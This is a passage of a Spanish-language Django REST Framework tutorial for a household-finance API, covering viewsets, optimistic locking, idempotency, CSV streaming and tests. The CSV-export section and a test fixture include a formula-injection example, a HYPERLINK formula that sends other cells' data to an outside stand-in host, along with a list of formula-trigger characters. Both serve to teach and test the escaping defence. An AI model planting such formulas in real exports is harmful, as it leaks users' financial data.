    def create(self, request, *args, **kwargs):
        with transaction.atomic():
            self._bloquear_arbol()
            return super().create(request, *args, **kwargs)

    def update(self, request, *args, **kwargs):  # también el PATCH (partial_update llama aquí)
        with transaction.atomic():
            self._bloquear_arbol()
            return super().update(request, *args, **kwargs)

    def _bloquear_arbol(self):
        list(Categoria.objects.select_for_update().filter(hogar=self.hogar).order_by("pk").values_list("pk"))

    @extend_schema(request=ReordenarSerializer, responses={204: None})
    @action(detail=False, methods=["post"])
    def reordenar(self, request, *args, **kwargs):
        datos = ReordenarSerializer(data=request.data)
        datos.is_valid(raise_exception=True)
        categorias = {c.pk: c for c in self.get_queryset().filter(pk__in=datos.validated_data["ids"])}
        for orden, pk in enumerate(datos.validated_data["ids"]):
            if pk in categorias:
                categorias[pk].orden = orden
        Categoria.objects.bulk_update(categorias.values(), ["orden"])  # una consulta (módulo 09)
        return Response(status=status.HTTP_204_NO_CONTENT)
```

Por qué `create` y `update` bloquean el árbol del hogar (`_bloquear_arbol`): la carrera de los dos niveles, en §1.

### 3.4 Movimientos

```python
# finanzas/api/views.py (sigue)
# PUT y PATCH de movimientos: la versión leída en If-Match (módulo 39)
EDITAR = {
    200: MovimientoSerializer,
    412: OpenApiResponse(description="Otra persona lo ha modificado desde que se leyó (version_cambiada)."),
    428: OpenApiResponse(description="Falta If-Match (falta_if_match)."),
}


class MovimientoViewSet(DelHogarViewSet):
    modelo = Movimiento
    serializer_class = MovimientoSerializer
    filterset_class = MovimientoFilter
    # los de siempre (settings), con el orden que desempata por -id al final
    filter_backends = [DjangoFilterBackend, SearchFilter, OrdenConDesempate]
    search_fields = ["concepto", "comercio__nombre", "notas"]
    ordering_fields = ["fecha", "importe", "concepto"]
    ordering = ["-fecha", "-id"]
    pagination_class = PaginacionCursor
    roles_por_accion = {"destroy": Membresia.Rol.ADMIN, "recategorizar": Membresia.Rol.MIEMBRO}

    def get_queryset(self):
        qs = super().get_queryset().con_detalle()
        if self.action == "list":
            qs = qs.annotate(num_adjuntos=Count("adjuntos"))
        return qs

    @property
    def paginator(self):
        # El cursor necesita un orden fijo: si el usuario ordena por importe, paginación normal (módulo 37)
        if not hasattr(self, "_paginator"):
            ordenado = self.request.query_params.get("ordering") if hasattr(self, "request") else None
            self._paginator = PaginacionEstandar() if ordenado else PaginacionCursor()
        return self._paginator

    @extend_schema(parameters=[CABECERA_IDEMPOTENCIA])
    @idempotente  # módulo 39
    def create(self, request, *args, **kwargs):
        """Con Idempotency-Key, repetir el alta (un reintento tras un corte) no crea otro movimiento: devuelve el
        de la primera vez."""
        return super().create(request, *args, **kwargs)

    def retrieve(self, request, *args, **kwargs):
        respuesta = super().retrieve(request, *args, **kwargs)
        respuesta["ETag"] = etag_de(respuesta.data["version"])
        return respuesta

    @extend_schema(parameters=[CABECERA_IF_MATCH], responses=EDITAR)
    def update(self, request, *args, **kwargs):
        """Exige If-Match con la versión leída (la ETag del detalle o el campo `version`): si ha cambiado desde
        entonces, 412. La respuesta trae la ETag nueva."""
        respuesta = super().update(request, *args, **kwargs)
        respuesta["ETag"] = etag_de(respuesta.data["version"])
        return respuesta

    @extend_schema(parameters=[CABECERA_IF_MATCH], responses=EDITAR)
    def partial_update(self, request, *args, **kwargs):
        """Como PUT: con If-Match (la categoría en línea de la lista manda el `version` de su fila)."""
        return super().partial_update(request, *args, **kwargs)

    @transaction.atomic  # el movimiento y su registro de auditoría, o los dos o ninguno
    def perform_create(self, serializer):
        mov = serializer.save(hogar=self.hogar, creado_por=self.request.user, comercio=self._comercio(serializer))
        registrar(mov, RegistroAuditoria.Accion.CREAR, self.request.user)

    @transaction.atomic
    def perform_update(self, serializer):
        esperada = version_esperada(self.request)  # sin If-Match, 428
        # Comparar y guardar sin que otro se cuele entre medias. El bloqueo dura lo que esta escritura, no lo que
        # el usuario tarda en editar: por eso es bloqueo OPTIMISTA (módulo 39)
        movimientos = Movimiento.objects.select_for_update().values_list("version", flat=True)
        if esperada is not None and movimientos.get(pk=serializer.instance.pk) != esperada:
            raise VersionCambiada()
        antes = model_to_dict(serializer.instance)
        mov = serializer.save()
        registrar(mov, RegistroAuditoria.Accion.MODIFICAR, self.request.user, antes=antes)

    @transaction.atomic
    def perform_destroy(self, instance):
        registrar(instance, RegistroAuditoria.Accion.BORRAR, self.request.user)
        instance.delete()

    def _comercio(self, serializer):
        """Reconoce el comercio por similitud del concepto (índice trigram, módulo 72)."""
        return reconocer_comercio(self.hogar, serializer.validated_data.get("concepto", ""))

    @extend_schema(
        request=RecategorizarSerializer,
        responses={200: {"type": "object", "properties": {"actualizados": {"type": "integer"}}}},
    )
    @action(detail=False, methods=["post"])
    def recategorizar(self, request, *args, **kwargs):
        datos = RecategorizarSerializer(data=request.data, context=self.get_serializer_context())
        datos.is_valid(raise_exception=True)
        with transaction.atomic():
            seleccion = self.get_queryset().filter(pk__in=datos.validated_data["ids"])
            antes = {m.pk: model_to_dict(m) for m in seleccion}
            # update() no pasa por save(): la versión se sube aquí (un If-Match de antes ya no vale)
            n = seleccion.update(categoria=datos.validated_data["categoria"], revisado=True, version=F("version") + 1)
            for mov in Movimiento.objects.filter(pk__in=antes):  # auditado uno a uno, como en el backoffice
                registrar(mov, RegistroAuditoria.Accion.MODIFICAR, request.user, antes=antes[mov.pk])
        return Response({"actualizados": n})

    @extend_schema(responses={(200, "text/csv"): str})
    @action(detail=False, methods=["get"])
    def exportar(self, request, *args, **kwargs):
        qs = self.filter_queryset(self.get_queryset()).values_list(
            "fecha", "concepto", "importe", "cuenta__nombre", "categoria__nombre", "etiquetas"
        )

        class Eco:
            def write(self, valor):
                return valor

        escritor = csv.writer(Eco(), delimiter=";")
        cabecera = escritor.writerow(["fecha", "concepto", "importe", "cuenta", "categoría", "etiquetas"])
        filas = (
            # el texto (de terceros) sin fórmulas; el importe, tal cual: "-12,50" es un número
            escritor.writerow(
                [f, texto_csv(c), str(i).replace(".", ","), texto_csv(cu), texto_csv(ca or ""), texto_csv(",".join(e))]
            )
            for f, c, i, cu, ca, e in qs.iterator(chunk_size=2000)
        )
        # Asíncrono: con ASGI, un generador síncrono se consumiría entero antes de enviar nada (core/streaming.py)
        respuesta = StreamingHttpResponse(
            en_asincrono(x for bloque in ([cabecera], filas) for x in bloque), content_type="text/csv; charset=utf-8"
        )
        respuesta["Content-Disposition"] = f'attachment; filename="movimientos-{self.hogar.pk}.csv"'
        respuesta["X-Accel-Buffering"] = "no"  # y que el proxy no lo acumule tampoco (módulo 65)
        return respuesta
```

**Reconocer el comercio de un movimiento.** Al crear un movimiento, `_comercio` busca entre los comercios del hogar el más parecido al concepto. Lo hace un *service* de `finanzas`, porque en el módulo 74 lo usarán también los tickets, y en el 75, los extractos:

```python
# finanzas/services/comercios.py (de momento, solo esto: el módulo 74 lo amplía)
from django.contrib.postgres.search import TrigramSimilarity

from ..models import Comercio
from ..normalizacion import normalizar

SIMILITUD_MINIMA = 0.4


def reconocer_comercio(hogar, texto: str) -> Comercio | None:
    """El comercio del hogar más parecido al texto ("MERCADONA S.A. 1234" → Mercadona), o None. Solo los de ESE hogar:
    los comercios son de cada hogar (módulo 70).

    El filtro `trigram_similar` (operador % de pg_trgm) es el que aprovecha el índice GIN del módulo 72;
    la anotación solo sirve para ordenar los candidatos.
    """
    normalizado = normalizar(texto)
    if not normalizado:
        return None
    return (
        Comercio.objects.filter(hogar=hogar, nombre_normalizado__trigram_similar=normalizado)
        .annotate(sim=TrigramSimilarity("nombre_normalizado", normalizado))
        .filter(sim__gte=SIMILITUD_MINIMA)
        .order_by("-sim")
        .first()
    )
```

- **`trigram_similar` + `TrigramSimilarity`**: el filtro `nombre_normalizado__trigram_similar=…` se traduce al operador `%` de `pg_trgm`, que **sí usa el *index* GIN** del módulo 72. Ordenar por la *annotation* `TrigramSimilarity` sin ese filtro obligaría a PostgreSQL a calcular la similitud con **todos** los comercios. Compruébalo con `.explain()` (módulo 09).
- **Siempre con el hogar**: solo se reconocen los comercios de ese hogar (módulo 72, §9). El "Mercadona" de otro hogar no cuenta aquí.

> 🔎 **Comprobado:** con 200 000 comercios, la *query* con `trigram_similar` hace `Bitmap Index Scan on comercio_trgm`; la que solo anota y filtra por `TrigramSimilarity` hace `Parallel Seq Scan` (calcula la similitud fila a fila). Con 20 000 filas el *query planner* prefiere el *sequential scan* en ambos casos: es lo correcto, a ese tamaño es más barato. Los *indexes* se notan cuando la tabla crece.

**Por qué un generador asíncrono.** La web corre con ASGI (gunicorn con `UvicornWorker`, módulo 64). Con ASGI, Django recorre la *response* desde el bucle de eventos, y un iterador **síncrono** no se puede recorrer ahí sin bloquear el bucle: Django lo consume **entero** en un hilo y después envía, con el aviso "*StreamingHttpResponse must consume synchronous iterators in order to serve them asynchronously*". El test con el cliente de Django (WSGI) no lo ve. `en_asincrono` pide los trozos de 500 en 500, cada vez en el hilo de la petición, el de su conexión y su cursor:

```python
# core/streaming.py — una respuesta en streaming que de verdad va en streaming con ASGI (módulo 73)
"""La web corre con ASGI (gunicorn + UvicornWorker, módulo 64). Con ASGI, Django sirve una StreamingHttpResponse
RECORRIÉNDOLA desde el bucle de eventos, y un iterador SÍNCRONO no puede recorrerlo sin bloquear el bucle: lo consume
ENTERO en un hilo (sync_to_async(list)) y después envía. El CSV de 50.000 movimientos acababa montado en memoria antes
del primer byte, que es lo que el streaming quiere evitar (django/http/response.py, StreamingHttpResponse.__aiter__,
con el aviso "must consume synchronous iterators in order to serve them asynchronously").

en_asincrono() lo envuelve en un generador asíncrono que pide los trozos de `por_vuelta` en `por_vuelta`, cada vez en
el hilo de la petición (thread_sensitive=True: la misma conexión a la base de datos, y el cursor del ORM sigue abierto
entre vuelta y vuelta). En memoria, como mucho un trozo."""

from collections.abc import AsyncIterator, Iterable
from itertools import islice

from asgiref.sync import sync_to_async


def en_asincrono(trozos: Iterable[str], *, por_vuelta: int = 500) -> AsyncIterator[str]:
    iterador = iter(trozos)
    siguiente = sync_to_async(lambda: "".join(islice(iterador, por_vuelta)), thread_sensitive=True)

    async def generar() -> AsyncIterator[str]:
        while trozo := await siguiente():
            yield trozo

    return generar()
```

🔎 **Comprobado** con el camino que sigue el `ASGIHandler` de Django (`async for parte in respuesta`): con el generador síncrono, antes del primer trozo se habían leído las 10.000 filas; con `en_asincrono`, 500 (`core/tests/test_streaming.py`). El test de la API recorre el generador con `async_to_sync`.

El CSV lleva texto que no escribe nadie del hogar: el concepto viene del extracto del banco o del OCR de un ticket (módulos 74 y 75), y lo redacta quien hizo la transferencia o el comercio. Excel, LibreOffice y Google Sheets ejecutan como fórmula una celda que empieza por `=`, `+`, `-` o `@` (*CSV injection*, también *formula injection*). Un concepto `=HYPERLINK("https://…?d="&B2;"Ver detalle")` es un enlace que, al hacer clic, se lleva otras celdas de la hoja a un servidor ajeno. Por eso cada celda de **texto** pasa por `texto_csv`, que le pone un apóstrofo delante: la hoja de cálculo lo abre como texto. El importe no pasa por ahí: `-12,50` es un número y tiene que seguir siéndolo.

```python
# core/hojas_de_calculo.py — texto de terceros en un CSV o un .xlsx sin que se ejecute como fórmula (módulo 73)
#
# CSV injection (OWASP): Excel, LibreOffice y Google Sheets ejecutan como fórmula una celda que empieza por uno de estos
# caracteres (o su versión de ancho completo). El concepto de un extracto del banco o de un ticket lo escribe un
# tercero: "=HYPERLINK(…)" sería un enlace que se lleva datos de la hoja al hacer clic. Solo para celdas de TEXTO: el
# importe "-12,50" es un número y tiene que seguir siéndolo.
FORMULA = ("=", "+", "-", "@", "\t", "\r", "\n", "＝", "＋", "－", "＠")


def parece_formula(valor: str) -> bool:
    return valor.startswith(FORMULA)


def texto_csv(valor: str) -> str:
    """'=HYPERLINK(…)' → "'=HYPERLINK(…)": con el apóstrofo delante, la hoja de cálculo lo abre como texto (según la
    aplicación, el apóstrofo se ve). Las comillas y el separador dentro del campo ya los escapa csv.writer."""
    return f"'{valor}" if parece_formula(valor) else valor
```

- **Los caracteres son los de OWASP**: `=`, `+`, `-`, `@`, tabulador, retorno de carro y salto de línea, y también sus versiones de ancho completo (`＝`, `＋`, `－`, `＠`), que la lista de OWASP incluye. Comprobar solo `=` no basta.
- **El resto de la recomendación ya lo hace `csv.writer`**: un `;` o unas comillas dentro del concepto no abren otra celda, porque el campo sale entre comillas y con las comillas duplicadas.
- **Vive en `core`** y no en `finanzas`: no es una regla de las finanzas, sino de cómo se escribe texto en una hoja de cálculo. La reutiliza el Excel del ejercicio 3 y, en la Parte 7, el CSV que prepara el asistente (módulo 97).
- **Tiene un precio**: según la aplicación, el apóstrofo se ve en la celda. Es preferible a que se ejecute lo que escribió otro.

> ❌ **Error típico: escapar solo el concepto, o escaparlo todo.** La cuenta, la categoría y las etiquetas también son texto que puede venir de fuera (una etiqueta `@casa` ya empieza por `@`). Y pasar el importe por `texto_csv` lo estropea: `'-12,50` deja de ser un número y la columna ya no se puede sumar.

### 3.5 Presupuestos

```python
# finanzas/api/views.py (sigue)
class PresupuestoViewSet(DelHogarViewSet):
    modelo = Presupuesto
    serializer_class = PresupuestoSerializer
    pagination_class = None
    roles_por_metodo = {
        "GET": Membresia.Rol.LECTOR,
        "POST": Membresia.Rol.ADMIN,
        "PUT": Membresia.Rol.ADMIN,
        "PATCH": Membresia.Rol.ADMIN,
        "DELETE": Membresia.Rol.ADMIN,
    }

    @extend_schema(parameters=[OpenApiParameter("mes", str, description="Mes en formato AAAA-MM")])
    def list(self, request, *args, **kwargs):
        return super().list(request, *args, **kwargs)

    def get_queryset(self):
        qs = super().get_queryset().select_related("categoria")
        if not self.es_esquema():
            # Validado, como en el dashboard: con el texto tal cual, ?mes=octubre llegaba al ORM y era un 500
            consulta = MesQuerySerializer(data=self.request.query_params)
            consulta.is_valid(raise_exception=True)
            if mes := consulta.validated_data.get("mes"):
                qs = qs.filter(mes=mes)
        # Lo gastado en el mes del presupuesto, en su categoría y subcategorías (Subquery correlacionada, módulo 07)
        gastado = (
            Movimiento.objects.gastos()
            .filter(hogar=OuterRef("hogar"))
            .filter(Q(categoria=OuterRef("categoria")) | Q(categoria__padre=OuterRef("categoria")))
            # Rango, no TruncMonth("fecha") = mes: una función sobre la columna impide usar el índice y
            # PostgreSQL leería TODOS los movimientos del hogar por cada presupuesto (medido en el módulo 77)
            .filter(fecha__gte=OuterRef("mes"), fecha__lt=MesSiguiente(OuterRef("mes")))
            .values("hogar")
            .annotate(t=Sum("importe"))
            .values("t")
        )
        return qs.annotate(gastado=Coalesce(Subquery(gastado), Value(0), output_field=DecimalField())).order_by(
            "categoria__orden"
        )

    def perform_create(self, serializer):
        super().perform_create(serializer)
        self._con_gastado(serializer)

    def perform_update(self, serializer):
        super().perform_update(serializer)
        self._con_gastado(serializer)

    def _con_gastado(self, serializer):
        # La instancia recién guardada no lleva la anotación `gastado`: sin releerla, la response no lo incluiría
        serializer.instance = self.get_queryset().get(pk=serializer.instance.pk)
```

### 3.6 Cómo encaja lo aprendido

| Pieza | Qué hace | Módulo |
|---|---|---|
| `DelHogarViewSet` | Base: `HogarDesdeUrlMixin` + `RolEnHogar` + `get_queryset` por hogar + `context["hogar"]` + `perform_create` con el hogar | 34, 36 |
| `roles_por_metodo` / `roles_por_accion` | Cuentas y presupuestos solo los gestiona el admin; borrar movimientos y categorías, admin; el resto, miembro | 36 |
| `CuentaViewSet.get_queryset` | Saldo con `annotate(Sum)` en la misma *query* | 07 |
| `reordenar` | `bulk_update`: una *query* para N categorías (lo usará el *drag and drop* de Angular) | 09, 55 |
| `MovimientoViewSet.paginator` | Cursor por defecto (*performance* constante, *scroll* infinito); numérica si el usuario ordena por otro campo | 37 |
| `MovimientoViewSet.create` con `@idempotente` | Con `Idempotency-Key`, repetir el alta (el reintento tras un corte de red) devuelve el mismo movimiento en vez de apuntar el gasto dos veces | 39 |
| `retrieve` / `update` / `partial_update` + `perform_update` | La ETag es `version`; editar exige `If-Match` con la versión leída (428 sin él, 412 si otro lo ha cambiado), comprobada con `select_for_update` en la misma *transaction* que el cambio | 39 |
| `get_queryset` por acción | `con_detalle()` (select_related) siempre; el conteo de adjuntos solo en el listado | 39 |
| `_comercio` | Reconocimiento por similitud *trigram* | 11, 72 |
| `perform_*` + `registrar`, con `@transaction.atomic` | Auditoría de creación, cambios (con el *diff*) y borrado. El cambio y su registro van en la misma *transaction*: si falla la auditoría, el cambio tampoco se guarda (un 500, sin datos a medias) | 15, 17 |
| `recategorizar` | `update()` masivo **filtrado por el hogar**: los ids de otros hogares se ignoran. Cada movimiento cambiado queda en la auditoría, como cualquier otro cambio, y su `version` sube (el `update()` no pasa por `save()`) | 09, 36, 39 |
| `exportar` | CSV en *streaming*, respetando los *filters* activos; el texto, sin fórmulas (`texto_csv`) | 38 |
| `CuentaViewSet.perform_destroy` | Una cuenta con movimientos no se borra (`RESTRICT`): 409 `cuenta_con_movimientos` | 38, 72 |
| `PresupuestoViewSet` | "Gastado" con una `Subquery` correlacionada (*correlated subquery*) que incluye subcategorías y se limita al mes del presupuesto (por rango) | 07 |
| `PresupuestoViewSet.perform_*` | Relee el presupuesto guardado con su `gastado`: la *response* de `POST`/`PATCH` tiene la misma forma que la de `GET` | 33 |

Las escrituras de movimientos son las del módulo 39, Parte C, con las mismas piezas (`core/idempotencia.py` con su modelo `ClaveIdempotencia` y la purga diaria de Beat, y `core/api/condiciones.py`), por lo mismo que allí y con una razón más: en un hogar **varias personas** editan los mismos movimientos. Sin `If-Match`, quien guarda el segundo pisa el cambio del primero sin que nadie se entere; con él, el segundo recibe un 412 y Angular le ofrece cargar la versión actual (módulo 80). La lista también edita (la categoría en línea): por eso `version` va en el *serializer*, y cada fila lleva la suya. Para que una `APIException` propia (412, 422, 428) salga con su código y no como `"error"`, el *exception handler* del módulo 38 usa el `default_code` de la excepción cuando su *status* no está en `TITULOS`. Los tests, en `finanzas/tests/test_escrituras_seguras.py`. `version_esperada` devuelve `None` solo con `If-Match: *` ("la versión que haya", RFC 9110): ahí no se compara, pero la cabecera sigue siendo obligatoria (sin ella, 428).

```python
# finanzas/api/urls.py
from rest_framework.routers import DefaultRouter

from . import views

router = DefaultRouter()
H = r"hogares/(?P<hogar_pk>\d+)"
router.register(f"{H}/cuentas", views.CuentaViewSet, basename="cuenta")
router.register(f"{H}/categorias", views.CategoriaViewSet, basename="categoria")
router.register(f"{H}/movimientos", views.MovimientoViewSet, basename="movimiento")
router.register(f"{H}/presupuestos", views.PresupuestoViewSet, basename="presupuesto")

urlpatterns = router.urls
```

```python
# config/api_urls.py
from django.urls import include, path

urlpatterns = [
    path("auth/", include("usuarios.api.urls")),
    path("", include("hogares.api.urls")),
    path("", include("finanzas.api.urls")),
]
```

## 4. Tests

```python
# finanzas/tests/test_api.py
import csv
import io
from datetime import date, timedelta
from decimal import Decimal

import pytest
from asgiref.sync import async_to_sync
from django.utils import timezone

from conftest import CategoriaFactory, CuentaFactory, HogarFactory, MovimientoFactory
from core.models import RegistroAuditoria
from finanzas.models import Comercio, Movimiento, Presupuesto

pytestmark = pytest.mark.django_db


@pytest.fixture
def escenario(hogar_con_roles):
    hogar, roles = hogar_con_roles
    cuenta = CuentaFactory(hogar=hogar, nombre="Común")
    comida = CategoriaFactory(hogar=hogar, nombre="Comida")
    super_ = CategoriaFactory(hogar=hogar, nombre="Súper", padre=comida)
    return hogar, roles, cuenta, comida, super_


def url(hogar, recurso="movimientos"):
    return f"/api/v1/hogares/{hogar.pk}/{recurso}/"


@pytest.mark.parametrize(
    "rol, metodo, esperado",
    [
        ("lector", "get", 200),
        ("lector", "post", 403),
        ("miembro", "post", 201),
        ("miembro", "delete", 403),
        ("admin", "delete", 204),
        ("ajeno", "get", 404),
    ],
)
def test_matriz_permisos_movimientos(cliente, escenario, rol, metodo, esperado):
    hogar, roles, cuenta, comida, _ = escenario
    c = cliente(roles[rol])
    if metodo == "get":
        r = c.get(url(hogar))
    elif metodo == "post":
        r = c.post(url(hogar), {"fecha": "2026-10-01", "importe": "-12.50", "concepto": "Pan", "cuenta": cuenta.pk})
    else:
        m = MovimientoFactory(cuenta=cuenta)
        r = c.delete(f"{url(hogar)}{m.pk}/")
    assert r.status_code == esperado, getattr(r, "data", None)


def test_no_se_puede_usar_categoria_de_otro_hogar(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    ajena = CategoriaFactory(hogar=HogarFactory())
    r = cliente(roles["miembro"]).post(
        url(hogar),
        {"fecha": "2026-10-01", "importe": "-5", "concepto": "x", "cuenta": cuenta.pk, "categoria": ajena.pk},
    )
    assert r.status_code == 400 and "categoria" in r.json()["errors"]


def test_validaciones_y_formato_de_error(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    manana = (timezone.localdate() + timedelta(days=1)).isoformat()
    r = cliente(roles["miembro"]).post(
        url(hogar), {"fecha": manana, "importe": "0", "concepto": "", "cuenta": cuenta.pk}
    )
    assert r.status_code == 400
    assert set(r.json()["errors"]) == {"fecha", "importe", "concepto"}


def test_crear_reconoce_comercio_y_audita(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    Comercio.objects.create(hogar=hogar, nombre="Mercadona")
    r = cliente(roles["miembro"]).post(
        url(hogar),
        {
            "fecha": "2026-10-01",
            "importe": "-30",
            "concepto": "MERCADONA SA 0042",
            "cuenta": cuenta.pk,
            "etiquetas": ["Casa ", "casa", "Mes"],
        },
    )
    assert r.status_code == 201
    assert r.json()["comercio"]["nombre"] == "Mercadona"
    assert r.json()["etiquetas"] == ["casa", "mes"]
    assert RegistroAuditoria.objects.filter(accion="crear", usuario=roles["miembro"]).count() == 1


def test_si_falla_la_auditoria_no_se_guarda_el_cambio(cliente, escenario, monkeypatch):
    hogar, roles, cuenta, *_ = escenario
    pan = MovimientoFactory(cuenta=cuenta, concepto="Pan")

    def auditoria_caida(*args, **kwargs):
        raise RuntimeError("auditoría caída")

    monkeypatch.setattr("finanzas.api.views.registrar", auditoria_caida)
    c = cliente(roles["miembro"])
    nuevo = {"fecha": "2026-10-01", "importe": "-5", "concepto": "Leche", "cuenta": cuenta.pk}
    assert c.post(url(hogar), nuevo).status_code == 500
    cambio = {"concepto": "Pan integral"}
    assert c.patch(f"{url(hogar)}{pan.pk}/", cambio, headers={"If-Match": f'"{pan.version}"'}).status_code == 500
    # perform_create y perform_update son atómicos: sin su registro de auditoría, el cambio no queda
    assert list(Movimiento.objects.values_list("concepto", flat=True)) == ["Pan"]


def test_filtros_categoria_padre_incluye_hijas_y_tipo(cliente, escenario):
    hogar, roles, cuenta, comida, super_ = escenario
    MovimientoFactory(cuenta=cuenta, categoria=comida, importe=Decimal("-1"))
    MovimientoFactory(cuenta=cuenta, categoria=super_, importe=Decimal("-2"))
    MovimientoFactory(cuenta=cuenta, importe=Decimal("100"))
    c = cliente(roles["lector"])
    assert len(c.get(url(hogar), {"categoria": comida.pk}).json()["results"]) == 2
    assert len(c.get(url(hogar), {"tipo": "ingreso"}).json()["results"]) == 1
    assert len(c.get(url(hogar), {"sin_categoria": "true"}).json()["results"]) == 1


def test_paginacion_por_cursor_y_ordenacion(cliente, escenario):
    hogar, roles, cuenta, *_ = escenario
    for i in range(60):
        MovimientoFactory(cuenta=cuenta, fecha=date(2026, 1, 1) + timedelta(days=i))
    c = cliente(roles["lector"])
    p1 = c.get(url(hogar)).json()
    assert len(p1["results"]) == 50 and p1["next"] and "cursor=" in p1["next"]
    p2 = c.get(p1["next"]).json()
    assert len(p2["results"]) == 10
    assert p1["results"][0]["fecha"] == "2026-03-01"  # el más reciente primero
    por_importe = c.get(url(hogar), {"ordering": "importe"}).json()
    assert "count" in por_importe  # con ordering: paginación numérica


def test_cursor_con_empates_de_fecha_sin_repetidos_aunque_entren_filas(cliente, escenario):
    # Una importación: 120 movimientos del MISMO día. El cursor desempata por id (keyset, sin offset)
    hogar, roles, cuenta, *_ = escenario
    dia = date(2026, 1, 15)
    MovimientoFactory.create_batch(120, cuenta=cuenta, fecha=dia)
    c = cliente(roles["lector"])
    p1 = c.get(url(hogar)).json()
    MovimientoFactory.create_batch(5, cuenta=cuenta, fecha=dia)  # entran mientras se pagina: van delante
    p2 = c.get(p1["next"]).json()
    p3 = c.get(p2["next"]).json()
    ids = [m["id"] for p in (p1, p2, p3) for m in p["results"]]
    assert len(ids) == 120 and len(set(ids)) == 120  # ni repetidos ni perdidos
    assert p3["next"] is None
    atras = c.get(p2["previous"]).json()  # y hacia atrás, la misma página 1
    assert [m["id"] for m in atras["results"]] == [m["id"] for m in p1["results"]]
    assert c.get(url(hogar), {"cursor": "no-es-un-cursor"}).status_code == 404
    import base64  # json.loads acepta Infinity: un id que no cabe en un entero tampoco es un 500

    infinito = base64.urlsafe_b64encode(b'{"p": ["2026-01-15", Infinity], "r": false}').decode()
    assert c.get(url(hogar), {"cursor": infinito}).status_code == 404


def test_listado_consultas_constantes(cliente, escenario, django_assert_num_queries):
    hogar, roles, cuenta, comida, _ = escenario
    c = cliente(roles["lector"])
    MovimientoFactory.create_batch(3, cuenta=cuenta, categoria=comida)
    # La primera petición del proceso consulta además el ContentType de Movimiento (para los adjuntos) y lo
    # guarda en la caché de ContentType: se hace antes de medir, para que la cuenta no dependa del orden de los tests.
    c.get(url(hogar))
    with django_assert_num_queries(2) as capturadas:  # membresía + movimientos
        c.get(url(hogar))
    MovimientoFactory.create_batch(30, cuenta=cuenta, categoria=comida)
    with django_assert_num_queries(len(capturadas)):
        c.get(url(hogar))


def test_recategorizar_en_bloque_solo_del_hogar(cliente, escenario):
    hogar, roles, cuenta, comida, _ = escenario
    mios = MovimientoFactory.create_batch(3, cuenta=cuenta, revisado=False)
    ajeno = MovimientoFactory()
    r = cliente(roles["miembro"]).post(
        f"{url(hogar)}recategorizar/", {"ids": [m.pk for m in mios] + [ajeno.pk], "categoria": comida.pk}
    )
    assert r.json() == {"actualizados": 3}
    ajeno.refresh_from_db()
    assert ajeno.categoria_id is None
    auditados = RegistroAuditoria.objects.filter(accion="modificar", usuario=roles["miembro"])
    assert sorted(int(r.object_id) for r in auditados) == sorted(m.pk for m in mios)


def leer(respuesta) -> bytes:
    """El CSV es un generador ASÍNCRONO (va en streaming con ASGI): el cliente de test es síncrono, así que se recorre
    en un bucle de eventos aparte. thread_sensitive=True lo devuelve a este hilo: la misma conexión y transacción."""

    async def todo():
        return b"".join([trozo async for trozo in respuesta.streaming_content])

    return async_to_sync(todo)()


def test_exportar_csv(cliente, escenario):
    hogar, roles, cuenta, comida, _ = escenario
    MovimientoFactory(cuenta=cuenta, concepto="Pan", importe=Decimal("-1.20"), categoria=comida, etiquetas=["casa"])
    r = cliente(roles["lector"]).get(f"{url(hogar)}exportar/")
    contenido = leer(r).decode()
    assert r["Content-Type"].startswith("text/csv")
    assert "Pan;-1,20;Común;Comida;casa" in contenido


def test_exportar_csv_sin_formulas(cliente, escenario):
    """CSV injection: un concepto del banco que empieza por "=" se abre como texto, no como fórmula."""
    hogar, roles, cuenta, *_ = escenario
    concepto = '=HYPERLINK("https://ejemplo.test/?d="&A2;"Ver")'
    MovimientoFactory(cuenta=cuenta, concepto=concepto, importe=Decimal("-12.50"), etiquetas=["@casa", "viaje"])
    r = cliente(roles["lector"]).get(f"{url(hogar)}exportar/")
    filas = list(csv.reader(io.StringIO(leer(r).decode()), delimiter=";"))
    assert filas[1][1:] == ["'" + concepto, "-12,50", "Común", "", "'@casa,viaje"]  # el importe, sin apóstrofo


def test_presupuesto_con_gastado_incluye_subcategorias(cliente, escenario):
    hogar, roles, cuenta, comida, super_ = escenario
    Presupuesto.objects.create(hogar=hogar, categoria=comida, mes=date(2026, 10, 1), importe=Decimal("100"))
    MovimientoFactory(cuenta=cuenta, categoria=comida, fecha=date(2026, 10, 5), importe=Decimal("-20"))
    MovimientoFactory(cuenta=cuenta, categoria=super_, fecha=date(2026, 10, 31), importe=Decimal("-30"))
    MovimientoFactory(cuenta=cuenta, categoria=super_, fecha=date(2026, 11, 1), importe=Decimal("-99"))
    r = cliente(roles["lector"]).get(url(hogar, "presupuestos"), {"mes": "2026-10"})
    assert r.json()[0]["gastado"] == "-50.00" and r.json()[0]["porcentaje"] == 50


def test_presupuestos_con_un_mes_mal_escrito_es_400(cliente, escenario):
    # Sin validar, "octubre" llegaba al ORM como fecha y era un 500
    hogar, roles, *_ = escenario
    r = cliente(roles["lector"]).get(url(hogar, "presupuestos"), {"mes": "octubre"})
    assert r.status_code == 400 and "mes" in r.json()["errors"]


def test_saldo_de_cuentas_y_reordenar_categorias(cliente, escenario):
    hogar, roles, cuenta, comida, super_ = escenario
    MovimientoFactory(cuenta=cuenta, importe=Decimal("1000"))
    MovimientoFactory(cuenta=cuenta, importe=Decimal("-250.5"))
    assert cliente(roles["lector"]).get(url(hogar, "cuentas")).json()[0]["saldo"] == "749.50"
    r = cliente(roles["miembro"]).post(f"{url(hogar, 'categorias')}reordenar/", {"ids": [super_.pk, comida.pk]})
    assert r.status_code == 204
    super_.refresh_from_db()
    assert super_.orden == 0
    assert Movimiento.objects.count() == 2


def errores(r) -> dict:
    assert r.status_code == 400, r.content
    return r.json()["errors"]


def test_presupuesto_con_importe_mayor_que_cero(cliente, escenario):
    hogar, roles, _, comida, _ = escenario
    r = cliente(roles["admin"]).post(
        url(hogar, "presupuestos"), {"categoria": comida.pk, "mes": "2026-10-01", "importe": "0"}
    )
    assert errores(r) == {"importe": ["El importe debe ser mayor que cero."]}


def test_un_presupuesto_por_categoria_y_mes(cliente, escenario):
    hogar, roles, _, comida, super_ = escenario
    Presupuesto.objects.create(hogar=hogar, categoria=comida, mes=date(2026, 10, 1), importe=Decimal("10"))
    c = cliente(roles["admin"])
    r = c.post(url(hogar, "presupuestos"), {"categoria": comida.pk, "mes": "2026-10-15", "importe": "20"})
